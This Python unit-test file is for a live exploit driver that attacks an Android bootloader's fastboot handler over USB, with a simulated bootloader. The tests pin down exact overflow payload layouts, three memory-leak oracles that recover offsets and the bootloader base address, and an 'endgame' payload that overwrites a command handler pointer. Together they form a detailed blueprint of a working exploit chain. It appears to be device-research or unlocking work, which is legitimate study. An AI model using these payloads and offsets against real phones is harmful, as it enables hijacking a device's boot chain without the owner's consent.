#!/usr/bin/env python3
"""Offline unit tests for fastboot_live.py (no USB hardware, no phone).

A SimABL fake reproduces the parts of the ABL fastboot state machine the live
driver depends on:
  * the 16 MiB bulk-OUT arm appears only after a command reply (IN completion);
  * a normal getvar command is answered only by send_command();
  * send_overflow_buffer() is called with arm_first=False by the scans;
  * Oracle A dispatch: "00001000" -> DATA when C == O24, FAIL unknown command
    when C < O24, reset (exception) when C > O24 (garbage node);
  * Oracle B dispatch: node {name = Xg+0x100, len = 32} and RX pattern at
    0..32 == pattern at 0x100 -> DATA when Xg == X, FAIL unknown command
    otherwise, reset when Xg is 'unmapped'.
  * Oracle C dispatch: node name = G = X+O24+0x18, len = 1..8; compares RX[0..len)
    with the simulated handler pointer mem[G..G+8) = B_ABL+0x3D920 using
    AsciiStrnCmp semantics (stops at NUL / first mismatch) -> DATA when equal.
  * Endgame dispatch: N = 0x100000+O24+0x20, RX = "getvar:version\0", window zero
    except handler at O24+0x18 -> records (handler, was_armed) and returns a silent
    timeout (the real device halts after persisting).
  * DATA -> data phase of 0x1000 bytes -> OKAY -> armed again.

Run: rawusb_venv\\Scripts\\python.exe -m unittest -v test_fastboot_live
"""
from __future__ import annotations

import io
import contextlib
import unittest

import fastboot_live as fl
import fastboot_rawusb as fr

O24 = 0x100018 + 0x80 * 5
LOW = fl.ORACLE_B_LOW_ANCHOR
HIGH = fl.ORACLE_B_HIGH_ANCHOR


class SimReset(RuntimeError):
    pass


def silent_log():
    def log(msg):
        pass
    return log


class SimABL:
    def __init__(self, *, o24=None, x=None, reset_at_c=None, reset_at_xg=None,
                 fail_msg=b"unknown command", all_unknown=False, b_abl=None,
                 c_reset_guess=None):
        self.o24 = o24
        self.x = x
        self.reset_at_c = reset_at_c
        self.reset_at_xg = reset_at_xg
        self.fail_msg = fail_msg
        self.all_unknown = all_unknown
        self.b_abl = b_abl
        self.c_reset_guess = c_reset_guess
        self.c_guesses = []          # Oracle C prefixes tried, in order
        self.endgame_payloads = []   # (handler, armed_before_shot)
        self.hung = False
        self.armed = False
        self.arm_calls = 0
        self.shots = 0
        self.data_writes = 0
        self.data_replies = 0
        self.patterns_seen = []
        self._pending = None  # bytes remaining of the download data phase

    # --- fastboot command path ------------------------------------------
    def send_command(self, cmd):
        if cmd != fl.ARM_CMD:
            raise AssertionError("unexpected normal command %r" % (cmd,))
        self.arm_calls += 1
        self.armed = True
        return b"OKAY", b"804263936"

    def bulk_out(self, data, timeout_ms=None):
        if self._pending is None:
            raise AssertionError("bulk_out outside data phase")
        n = len(data)
        if n > self._pending:
            raise AssertionError("data phase overrun")
        self._pending -= n
        self.data_writes += n
        return n

    def read_response(self, collect_info=None, echo_info=None):
        if self._pending == 0:
            self._pending = None
            self.armed = True
            self.data_replies += 1
            return b"OKAY", b""
        return b"", b"<timeout>"

    # --- overflow path ----------------------------------------------------
    def send_overflow_buffer(self, buf, chunk=1 << 16, arm_first=True, verbose=False):
        if arm_first:
            raise AssertionError("scan shot must not arm (arm_first=True)")
        if not self.armed:
            return b"", b"<timeout>"
        self.armed = False
        self.shots += 1
        n = len(buf)
        if n > 0x100000 and buf[0:8] == b"00001000" and buf[8:9] == b"\0":
            c = n - 0x100000 - 0x14
            if buf[0x100000 + c:n] != bytes(0x14):
                raise AssertionError("Oracle A window at C is not zeroed")
            if self.reset_at_c is not None and c == self.reset_at_c:
                raise SimReset("unmapped node at C=%#x" % c)
            if self.all_unknown or (self.o24 is not None and c < self.o24):
                self.armed = True
                return b"FAIL", self.fail_msg
            if self.o24 is not None and c == self.o24:
                self._pending = 0x1000
                return b"DATA", b"00001000"
            raise SimReset("garbage node at C=%#x" % c)
        # endgame shot: N = 0x100000+O24+0x20, RX getvar:version, handler at O24+0x18
        if self.o24 is not None and n == 0x100000 + self.o24 + 0x20 \
                and bytes(buf[:15]) == b"getvar:version\0":
            if bytes(buf[0x100000:0x100000 + self.o24 + 0x18]) != bytes(self.o24 + 0x18):
                raise AssertionError("endgame window below the node is not zero")
            if bytes(buf[15:0x100000]) != bytes(0x100000 - 15):
                raise AssertionError("endgame RX tail is not zero")
            handler = int.from_bytes(buf[0x100000 + self.o24 + 0x18:
                                          0x100000 + self.o24 + 0x20], "little")
            # the early `if not self.armed` guard above already returned a silent
            # timeout, so a shot reaching this branch was armed at entry
            self.endgame_payloads.append((handler, True))
            self.armed = False
            self.hung = True
            return b"", b"<timeout>"
        # Oracle C: node name == G = X + O24 + 0x18, len 1..8
        if self.o24 is not None and n == 0x100000 + self.o24 + 0x18:
            name_ptr = int.from_bytes(buf[0x100000 + self.o24 + 8:
                                           0x100000 + self.o24 + 16], "little")
            length = int.from_bytes(buf[0x100000 + self.o24 + 16:
                                          0x100000 + self.o24 + 20], "little")
            if self.x is not None and name_ptr == self.x + self.o24 + 0x18:
                if self.b_abl is None:
                    raise AssertionError("Oracle C shot without b_abl")
                if not (1 <= length <= 8):
                    raise AssertionError("Oracle C len=%d" % length)
                guess = bytes(buf[0:length])
                if bytes(buf[length:length + 9]) != b"00001000\0":
                    raise AssertionError("Oracle C handler arg misplaced: %r"
                                         % bytes(buf[length:length + 10]))
                if bytes(buf[0x100000:0x100000 + self.o24]) != bytes(self.o24):
                    raise AssertionError("Oracle C window below the node is not zero")
                self.c_guesses.append(guess)
                if self.c_reset_guess is not None and guess.startswith(self.c_reset_guess):
                    raise SimReset("Oracle C reset at guess %s" % guess.hex())
                mem = (self.b_abl + 0x3D920).to_bytes(8, "little")
                matched = True
                for k in range(length):
                    if guess[k] == 0:
                        matched = (mem[k] == 0)
                        break
                    if guess[k] != mem[k]:
                        matched = False
                        break
                if matched:
                    self._pending = 0x1000
                    return b"DATA", b"00001000"
                self.armed = True
                return b"FAIL", self.fail_msg
        if n > 0x100000 and buf[0:1] in (b"Q", b"Z"):
            if self.o24 is None:
                raise AssertionError("Oracle B shot without a known O24")
            if n != 0x100000 + self.o24 + 0x18:
                raise AssertionError("Oracle B N=%#x does not match O24=%#x" % (n, self.o24))
            pat = bytes(buf[0:32])
            if bytes(buf[0x20:0x29]) != b"00001000\0":
                raise AssertionError("Oracle B arg window wrong: %r" % bytes(buf[0x20:0x2c]))
            if bytes(buf[0x100:0x120]) != pat:
                raise AssertionError("Oracle B pattern copy at 0x100 missing")
            name_ptr = int.from_bytes(buf[0x100000 + self.o24 + 8:
                                           0x100000 + self.o24 + 16], "little")
            length = int.from_bytes(buf[0x100000 + self.o24 + 16:
                                          0x100000 + self.o24 + 20], "little")
            self.patterns_seen.append(pat)
            xg = name_ptr - 0x100
            if self.reset_at_xg is not None and xg == self.reset_at_xg:
                raise SimReset("unmapped Xg=%#x" % xg)
            if self.x is not None and xg == self.x and length == 32:
                self._pending = 0x1000
                return b"DATA", b"00001000"
            self.armed = True
            return b"FAIL", self.fail_msg
        raise AssertionError("unrecognised shot buffer (len=%#x, head=%r)" % (n, bytes(buf[:8])))


class PayloadTests(unittest.TestCase):
    def test_phase1_payload(self):
        b = fl.build_phase1_payload()
        self.assertEqual(len(b), 0x100010)
        self.assertEqual(bytes(b[:24]), b"getvar:max-download-size")
        self.assertEqual(b[24], 0)  # NUL from the zero fill
        self.assertEqual(bytes(b[24:]), bytes(0x100010 - 24))
        fr.validate_overflow_transfer(len(b))

    def test_oracle_a_payload_and_alignment(self):
        for i in range(8):
            c = fl.ORACLE_A_START + fl.ORACLE_A_STEP * i
            b = fl.build_oracle_a_payload(c)
            self.assertEqual(len(b), 0x100000 + c + 0x14)
            self.assertEqual(bytes(b[:9]), b"00001000\0")
            self.assertEqual(len(b) % 512 != 0 or len(b) == 0x1000000, True)
            fr.validate_overflow_transfer(len(b))
            self.assertEqual(bytes(b[0x100000 + c:]), bytes(0x14))

    def test_oracle_a_lattice_matches_design(self):
        self.assertEqual(fl.ORACLE_A_START, 0x100018)
        self.assertEqual(fl.ORACLE_A_STEP, 0x80)
        self.assertEqual(fl.ORACLE_A_CAP, 0x200000)
        self.assertTrue(fl.ORACLE_A_START % 0x80 == 0x18)

    def test_oracle_b_payload(self):
        o24, xg = 0x10a018, LOW - 0x1000 * 9
        for pat in (fl.P1_PATTERN, fl.P2_PATTERN):
            b = fl.build_oracle_b_payload(o24, xg, pat)
            self.assertEqual(len(b), 0x100000 + o24 + 0x18)
            self.assertEqual(bytes(b[0:32]), pat)
            self.assertEqual(bytes(b[0x20:0x29]), b"00001000\0")
            self.assertEqual(bytes(b[0x100:0x120]), pat)
            self.assertEqual(int.from_bytes(b[0x100000 + o24 + 8:0x100000 + o24 + 16], "little"),
                             xg + 0x100)
            self.assertEqual(int.from_bytes(b[0x100000 + o24 + 16:0x100000 + o24 + 20], "little"),
                             32)
            self.assertEqual(bytes(b[0x29:0x100]), bytes(0x100 - 0x29))
            self.assertEqual(bytes(b[0x120:0x100000]), bytes(0x100000 - 0x120))
            fr.validate_overflow_transfer(len(b))
        with self.assertRaises(ValueError):
            fl.build_oracle_b_payload(o24, xg, b"short")

    def test_forbidden_command_guard(self):
        fl.assert_changed_bytes_safe(b"\0" * 64)
        with self.assertRaises(AssertionError):
            fl.assert_changed_bytes_safe(b"flash:boot_a\0" + b"\0" * 64)
        with self.assertRaises(AssertionError):
            fl.assert_changed_bytes_safe(b"erase:boot_a\0" + b"\0" * 64)
        with self.assertRaises(AssertionError):
            fl.assert_changed_bytes_safe(b"oem off-mode-charge 0\0" + b"\0" * 64)

    def test_oracle_b_candidates(self):
        self.assertEqual([(w, k, x) for w, k, x in fl.oracle_b_candidates("low", 0, 2)],
                         [("low", 0, LOW), ("low", 1, LOW - 0x1000), ("low", 2, LOW - 0x2000)])
        self.assertEqual([(w, k, x) for w, k, x in fl.oracle_b_candidates("high", 1, 2)],
                         [("high", 1, HIGH - 0x1000), ("high", 2, HIGH - 0x2000)])
        both = list(fl.oracle_b_candidates("both", 0, 1))
        self.assertEqual(len(both), 4)
        self.assertEqual(fl.ORACLE_B_LOW_ANCHOR, 0x9FE52000)
        self.assertEqual(fl.ORACLE_B_HIGH_ANCHOR, 0xA00F9000)

    def test_constants(self):
        self.assertEqual(fl.FASTBOOT_VID, 0x18D1)
        self.assertEqual(fl.FASTBOOT_PID, 0xD00D)
        self.assertEqual(fr.FASTBOOT_PID, 0x4EE7)  # audited tool untouched


class OracleATests(unittest.TestCase):
    def test_finds_o24_and_finishes_data_phase(self):
        fb = SimABL(o24=O24)
        buf_out = io.StringIO()
        with contextlib.redirect_stdout(buf_out):
            rc = fl.run_oracle_a(fb, silent_log(), arm_first=True)
        self.assertEqual(rc, 0)
        self.assertEqual(fb.arm_calls, 1)
        self.assertEqual(fb.shots, 6)          # i=0..4 FAIL, i=5 DATA
        self.assertEqual(fb.data_writes, 0x1000)
        self.assertEqual(fb.data_replies, 1)
        self.assertTrue(fb.armed)

    def test_hit_at_first_candidate(self):
        fb = SimABL(o24=fl.ORACLE_A_START)
        self.assertEqual(fl.run_oracle_a(fb, silent_log(), arm_first=True), 0)
        self.assertEqual(fb.shots, 1)

    def test_unexpected_fail_stops(self):
        fb = SimABL(o24=O24, fail_msg=b"GetVar Variable Not found")
        self.assertEqual(fl.run_oracle_a(fb, silent_log(), arm_first=True), 4)
        self.assertEqual(fb.shots, 1)

    def test_cap_reached_returns_5(self):
        fb = SimABL(o24=None, all_unknown=True)
        cap = fl.ORACLE_A_START + fl.ORACLE_A_STEP * 3
        self.assertEqual(fl.run_oracle_a(fb, silent_log(), arm_first=True, cap=cap), 5)
        self.assertEqual(fb.shots, 4)

    def test_reset_reports_stop_and_last_good_c(self):
        fb = SimABL(o24=O24, reset_at_c=fl.ORACLE_A_START + fl.ORACLE_A_STEP * 2)
        logs = []
        rc = fl.run_oracle_a(fb, logs.append, arm_first=True)
        self.assertEqual(rc, 3)
        self.assertTrue(any("STOP" in m and "do NOT scan further" in m for m in logs), logs)
        self.assertTrue(any("last-good C=%#x" % (fl.ORACLE_A_START + fl.ORACLE_A_STEP) in m
                            for m in logs), logs)
        self.assertTrue(any("--start-i 2" in m for m in logs), logs)
        self.assertEqual(fb.arm_calls, 1)
        self.assertEqual(fb.shots, 3)

    def test_no_arm_means_timeout(self):
        fb = SimABL(o24=O24)  # never armed
        self.assertEqual(fl.run_oracle_a(fb, silent_log(), arm_first=False), 3)
        self.assertEqual(fb.shots, 0)


class OracleBTests(unittest.TestCase):
    def make_fb(self, x, **kw):
        fb = SimABL(o24=0x10a018, x=x, **kw)
        fb.armed = True  # armed by Oracle A's last reply
        return fb

    def test_finds_x_and_confirms(self):
        x = LOW - 0x1000 * 7
        fb = self.make_fb(x)
        rc = fl.run_oracle_b(fb, silent_log(), o24=0x10a018, world="low", max_k=64)
        self.assertEqual(rc, 0)
        self.assertEqual(fb.patterns_seen, [fl.P1_PATTERN] * 8 + [fl.P2_PATTERN])
        self.assertEqual(fb.shots, 9)          # 7 FAIL + DATA + confirm
        self.assertEqual(fb.data_writes, 0x2000)
        self.assertEqual(fb.data_replies, 2)

    def test_high_world(self):
        x = HIGH - 0x1000 * 3
        fb = self.make_fb(x)
        rc = fl.run_oracle_b(fb, silent_log(), o24=0x10a018, world="high", max_k=16)
        self.assertEqual(rc, 0)

    def test_no_confirm(self):
        x = LOW
        fb = self.make_fb(x)
        rc = fl.run_oracle_b(fb, silent_log(), o24=0x10a018, world="low", max_k=0,
                             confirm=False)
        self.assertEqual(rc, 0)
        self.assertEqual(fb.patterns_seen, [fl.P1_PATTERN])
        self.assertEqual(fb.data_writes, 0x1000)

    def test_unarmed_timeout(self):
        fb = SimABL(o24=0x10a018, x=LOW)  # armed=False
        rc = fl.run_oracle_b(fb, silent_log(), o24=0x10a018, world="low", max_k=4)
        self.assertEqual(rc, 3)
        self.assertEqual(fb.shots, 0)

    def test_arm_first_is_sent_when_asked(self):
        fb = SimABL(o24=0x10a018, x=LOW)  # unarmed; arm_first will arm it
        rc = fl.run_oracle_b(fb, silent_log(), o24=0x10a018, world="low", max_k=0,
                             arm_first=True)
        self.assertEqual(rc, 0)
        self.assertEqual(fb.arm_calls, 1)

    def test_reset_mid_scan_reports_resume(self):
        x = LOW - 0x1000 * 7
        fb = self.make_fb(x, reset_at_xg=LOW - 0x1000 * 3)
        logs = []
        rc = fl.run_oracle_b(fb, logs.append, o24=0x10a018, world="low", max_k=16)
        self.assertEqual(rc, 3)
        self.assertTrue(any("--start-k 3" in m and "--arm-first" in m for m in logs), logs)
        self.assertEqual(fb.shots, 4)

    def test_exhausted_returns_5(self):
        fb = self.make_fb(LOW - 0x1000 * 100)
        rc = fl.run_oracle_b(fb, silent_log(), o24=0x10a018, world="low", max_k=3)
        self.assertEqual(rc, 5)
        self.assertEqual(fb.shots, 4)

    def test_bad_o24_rejected(self):
        fb = self.make_fb(LOW)
        self.assertEqual(fl.run_oracle_b(fb, silent_log(), o24=0), 2)
        self.assertEqual(fl.run_oracle_b(fb, silent_log(), o24=0x1000000), 2)


class OracleCPayloadTests(unittest.TestCase):
    def test_oracle_c_payload(self):
        o24, x = 0x10a018, LOW
        for prefix in (b"\x20", b"\x20\xf9", b"\x20\xf9\x3c", b"\x20\xf9\x3c\x5a",
                       b"\x20\xf9\x3c\x5a\0\0\0\0"):
            b = fl.build_oracle_c_payload(o24, x, prefix)
            self.assertEqual(len(b), 0x100000 + o24 + 0x18)
            self.assertEqual(len(b) % 512 != 0, True)
            self.assertEqual(bytes(b[0:len(prefix)]), prefix)
            self.assertEqual(bytes(b[len(prefix):len(prefix) + 9]), b"00001000\0")
            self.assertEqual(int.from_bytes(b[0x100000 + o24 + 8:0x100000 + o24 + 16], "little"),
                             x + o24 + 0x18)
            self.assertEqual(int.from_bytes(b[0x100000 + o24 + 16:0x100000 + o24 + 20], "little"),
                             len(prefix))
            # handler slot @O24+0x18 stays zero: the write stops at O24+0x18
            self.assertEqual(bytes(b[0x100000 + o24 + 0x18:]), b"")
            self.assertEqual(bytes(b[0x100000:0x100000 + o24]), bytes(o24))
            fr.validate_overflow_transfer(len(b))
        with self.assertRaises(ValueError):
            fl.build_oracle_c_payload(o24, x, b"")
        with self.assertRaises(ValueError):
            fl.build_oracle_c_payload(o24, x, b"\x20" * 9)

    def test_oracle_c_candidates(self):
        self.assertEqual(fl.oracle_c_next_candidates(b""), [0x20])
        wide = fl.oracle_c_next_candidates(b"", wide_b0=True)
        self.assertEqual(len(wide), 256)
        self.assertEqual(wide[0], 0x20)
        self.assertEqual(set(wide), set(range(256)))
        self.assertEqual(fl.oracle_c_next_candidates(b"\x20"),
                         list(range(0x09, 0x100, 0x10)))
        self.assertEqual(fl.oracle_c_next_candidates(b"\x20\x09"), list(range(256)))
        # b3 candidates are filtered by the B_ABL range 0x58900000..0x5B100000
        self.assertEqual(fl.oracle_c_next_candidates(b"\x20\x29\x40"), [0x59, 0x5A])
        self.assertEqual(fl.oracle_c_next_candidates(b"\x20\x09\x00"), [0x59, 0x5A, 0x5B])
        self.assertEqual(fl.oracle_c_next_candidates(b"\x20\xf9\xff"), [0x58, 0x59, 0x5A])
        self.assertEqual(fl.oracle_c_next_candidates(b"\x20\x09\x3c\x5a"), [])
        self.assertEqual(fl.oracle_c_next_candidates(b"\x20\x09\x3c\x5a\x00"), [])


class OracleCTests(unittest.TestCase):
    B_ABL = 0x5A3C5000  # pointer = 0x5A402920: bytes 20 29 40 5a

    def make_fb(self, b_abl, **kw):
        fb = SimABL(o24=O24, x=LOW, b_abl=b_abl, **kw)
        fb.armed = True  # armed by the previous Oracle reply (same session)
        return fb

    def test_leaks_b_abl_full_scan(self):
        fb = self.make_fb(self.B_ABL)
        logs = []
        rc = fl.run_oracle_c(fb, logs.append, o24=O24, x=LOW)
        self.assertEqual(rc, 0, "\n".join(logs))
        # 1 (b0) + 3 (b1: 09,19,29) + 65 (b2: 00..40) + 2 (b3: 59,5a) + 1 (len=8 confirm)
        self.assertEqual(len(fb.c_guesses), 1 + 3 + 65 + 2 + 1)
        self.assertEqual(fb.c_guesses[0], b"\x20")
        self.assertEqual(fb.c_guesses[-2], bytes([0x20, 0x29, 0x40, 0x5A]))
        self.assertEqual(fb.c_guesses[-1], bytes([0x20, 0x29, 0x40, 0x5A, 0, 0, 0, 0]))
        self.assertTrue(fb.armed)
        self.assertTrue(any("B_ABL=0x5a3c5000" in m for m in logs), logs)
        self.assertTrue(any("DONE" in m for m in logs), logs)

    def test_leaks_with_high_anchor_and_b1_0x09(self):
        b_abl = 0x59003000  # ptr 0x59040920 -> bytes 20 09 04 59 (b1 first candidate)
        fb = self.make_fb(b_abl)
        logs = []
        rc = fl.run_oracle_c(fb, logs.append, o24=O24, x=LOW)
        self.assertEqual(rc, 0, "\n".join(logs))
        self.assertEqual(len(fb.c_guesses), 1 + 1 + 5 + 1 + 1)
        self.assertTrue(any("B_ABL=0x59003000" in m for m in logs), logs)

    def test_resume_with_known_prefix(self):
        fb = self.make_fb(self.B_ABL)
        rc = fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW, known=bytes([0x20, 0x29]))
        self.assertEqual(rc, 0)
        # 1 verification (len=2) + 65 (b2) + 2 (b3) + 1 confirm
        self.assertEqual(len(fb.c_guesses), 1 + 65 + 2 + 1)
        self.assertEqual(fb.c_guesses[0], b"\x20\x29")

    def test_resume_with_start_v(self):
        fb = self.make_fb(self.B_ABL)
        rc = fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW,
                             known=bytes([0x20, 0x29]), start_v=0x40)
        self.assertEqual(rc, 0)
        # 1 verification + 1 (0x40) + 2 (b3) + 1 confirm
        self.assertEqual(len(fb.c_guesses), 1 + 1 + 2 + 1)

    def test_invalid_known_rejected(self):
        fb = self.make_fb(self.B_ABL)
        self.assertEqual(fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW,
                                         known=bytes([0x21])), 2)
        self.assertEqual(fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW,
                                         known=bytes([0x20, 0x00])), 2)
        self.assertEqual(fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW,
                                         known=bytes([0x20, 0x29, 0x40, 0x5A, 0])), 2)
        self.assertEqual(fb.c_guesses, [])

    def test_known_prefix_mismatch_stops(self):
        fb = self.make_fb(self.B_ABL)
        rc = fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW, known=bytes([0x20, 0x19]))
        self.assertEqual(rc, 4)
        self.assertEqual(len(fb.c_guesses), 1)

    def test_reset_mid_scan_reports_resume(self):
        fb = self.make_fb(self.B_ABL, c_reset_guess=bytes([0x20, 0x29, 0x10]))
        logs = []
        rc = fl.run_oracle_c(fb, logs.append, o24=O24, x=LOW)
        self.assertEqual(rc, 3)
        self.assertTrue(any("--known 2029 --start-v 0x10" in m for m in logs), logs)

    def test_exhausted_returns_5(self):
        # b0 = 0x21: not in the fixed candidate set -> exhausted at byte 0
        fb = self.make_fb(0x5A3C5001)
        self.assertEqual(fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW), 5)
        self.assertEqual(len(fb.c_guesses), 1)

    def test_wide_b0_finds_unaligned_b0(self):
        fb = self.make_fb(0x5A3C5001)  # pointer 0x5A402921 -> b0 = 0x21
        logs = []
        rc = fl.run_oracle_c(fb, logs.append, o24=O24, x=LOW, wide_b0=True)
        self.assertEqual(rc, 0, "\n".join(logs))
        self.assertTrue(any("B_ABL=0x5a3c5001" in m for m in logs), logs)

    def test_out_of_range_pointer_returns_4(self):
        # pointer 0x5C03D920 -> b3 0x5c out of the candidate set; b0..b2 scanned then
        # the b3 candidate list (filtered into range) cannot match -> rc 5
        fb = self.make_fb(0x5C000000)
        self.assertEqual(fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW), 5)

    def test_unarmed_timeout(self):
        fb = self.make_fb(self.B_ABL)
        fb.armed = False
        self.assertEqual(fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW), 3)
        self.assertEqual(fb.c_guesses, [])

    def test_bad_args(self):
        fb = self.make_fb(self.B_ABL)
        self.assertEqual(fl.run_oracle_c(fb, silent_log(), o24=0, x=LOW), 2)
        self.assertEqual(fl.run_oracle_c(fb, silent_log(), o24=O24, x=LOW + 1), 2)


class EndgameTests(unittest.TestCase):
    B_ABL = 0x5A3C5000

    def make_fb(self):
        fb = SimABL(o24=O24, x=LOW, b_abl=self.B_ABL)
        fb.armed = True
        return fb

    def test_endgame_payload(self):
        b = fl.build_endgame_payload(O24, self.B_ABL)
        self.assertEqual(len(b), 0x100000 + O24 + 0x20)
        self.assertEqual(len(b) % 512 != 0, True)
        self.assertEqual(bytes(b[:14]), b"getvar:version")
        self.assertEqual(b[14], 0)
        self.assertEqual(bytes(b[15:0x100000]), bytes(0x100000 - 15))
        self.assertEqual(bytes(b[0x100000:0x100000 + O24 + 0x18]), bytes(O24 + 0x18))
        self.assertEqual(int.from_bytes(b[0x100000 + O24 + 0x18:], "little"),
                         self.B_ABL + 0x22A84)
        fr.validate_overflow_transfer(len(b))

    def test_validate_args(self):
        self.assertEqual(fl.validate_endgame_args(O24, LOW, self.B_ABL), [])
        self.assertTrue(fl.validate_endgame_args(O24 + 1, LOW, self.B_ABL))
        self.assertTrue(fl.validate_endgame_args(0x1000, LOW, self.B_ABL))
        self.assertTrue(fl.validate_endgame_args(O24, LOW + 0x10, self.B_ABL))
        self.assertTrue(fl.validate_endgame_args(O24, LOW, 0x5C000000))
        self.assertTrue(fl.validate_endgame_args(O24, LOW, self.B_ABL + 0x10))

    def test_expected_timeout_and_hang(self):
        fb = self.make_fb()
        logs = []
        rc = fl.run_endgame(fb, logs.append, o24=O24, x=LOW, b_abl=self.B_ABL)
        self.assertEqual(rc, 0, "\n".join(logs))
        self.assertEqual(fb.endgame_payloads, [(self.B_ABL + 0x22A84, True)])
        self.assertTrue(fb.hung)
        self.assertTrue(any("NO REPLY" in m for m in logs), logs)

    def test_unexpected_reply_returns_4(self):
        class ReplySim(SimABL):
            def send_overflow_buffer(self, buf, chunk=1 << 16, arm_first=True, verbose=False):
                return b"OKAY", b""

        fb = ReplySim(o24=O24, x=LOW, b_abl=self.B_ABL)
        fb.armed = True
        logs = []
        rc = fl.run_endgame(fb, logs.append, o24=O24, x=LOW, b_abl=self.B_ABL)
        self.assertEqual(rc, 4)
        self.assertTrue(any("UNEXPECTED" in m for m in logs), logs)

    def test_invalid_args_sends_nothing(self):
        fb = self.make_fb()
        self.assertEqual(fl.run_endgame(fb, silent_log(), o24=O24 + 4, x=LOW,
                                        b_abl=self.B_ABL), 2)
        self.assertEqual(fl.run_endgame(fb, silent_log(), o24=O24, x=LOW,
                                        b_abl=0x5C000000), 2)
        self.assertEqual(fb.endgame_payloads, [])

    def test_chained_oracle_c_then_endgame(self):
        fb = self.make_fb()
        logs = []
        rc = fl.run_oracle_c(fb, logs.append, o24=O24, x=LOW)
        self.assertEqual(rc, 0)
        self.assertTrue(fb.armed)
        rc = fl.run_endgame(fb, logs.append, o24=O24, x=LOW, b_abl=self.B_ABL)
        self.assertEqual(rc, 0)
        self.assertTrue(fb.hung)
        self.assertEqual(fb.endgame_payloads[-1], (self.B_ABL + 0x22A84, True))

    def test_save_payload(self):
        import tempfile, os
        fb = self.make_fb()
        with tempfile.TemporaryDirectory() as td:
            p = os.path.join(td, "endgame.bin")
            rc = fl.run_endgame(fb, silent_log(), o24=O24, x=LOW, b_abl=self.B_ABL,
                                save_path=p)
            self.assertEqual(rc, 0)
            with open(p, "rb") as fh:
                data = fh.read()
            self.assertEqual(len(data), 0x100000 + O24 + 0x20)
            self.assertEqual(data, fl.build_endgame_payload(O24, self.B_ABL))


class Phase1Tests(unittest.TestCase):
    def test_phase1_pass(self):
        class P1Sim:
            def __init__(self):
                self.armed = False
                self.cmds = []
            def send_command(self, cmd):
                self.cmds.append(cmd)
                self.armed = True
                return b"OKAY", b"804263936"
            def send_overflow_buffer(self, buf, chunk=1 << 16, arm_first=True, verbose=False):
                assert arm_first is False
                assert len(buf) == 0x100010
                assert buf[:24] == b"getvar:max-download-size" and buf[24] == 0
                return b"OKAY", b"804263936"
        fb = P1Sim()
        self.assertEqual(fl.run_phase1(fb, silent_log()), 0)
        self.assertEqual(fb.cmds, [fl.ARM_CMD])

    def test_phase1_timeout_is_anomaly(self):
        class P1Timeout:
            def send_command(self, cmd):
                return b"OKAY", b"804263936"
            def send_overflow_buffer(self, buf, chunk=1 << 16, arm_first=True, verbose=False):
                return b"", b"<timeout>"
        self.assertEqual(fl.run_phase1(P1Timeout(), silent_log()), 3)

    def test_phase1_mismatch(self):
        class P1Bad:
            def send_command(self, cmd):
                return b"OKAY", b"804263936"
            def send_overflow_buffer(self, buf, chunk=1 << 16, arm_first=True, verbose=False):
                return b"OKAY", b"1234"
        self.assertEqual(fl.run_phase1(P1Bad(), silent_log()), 4)


if __name__ == "__main__":
    unittest.main()
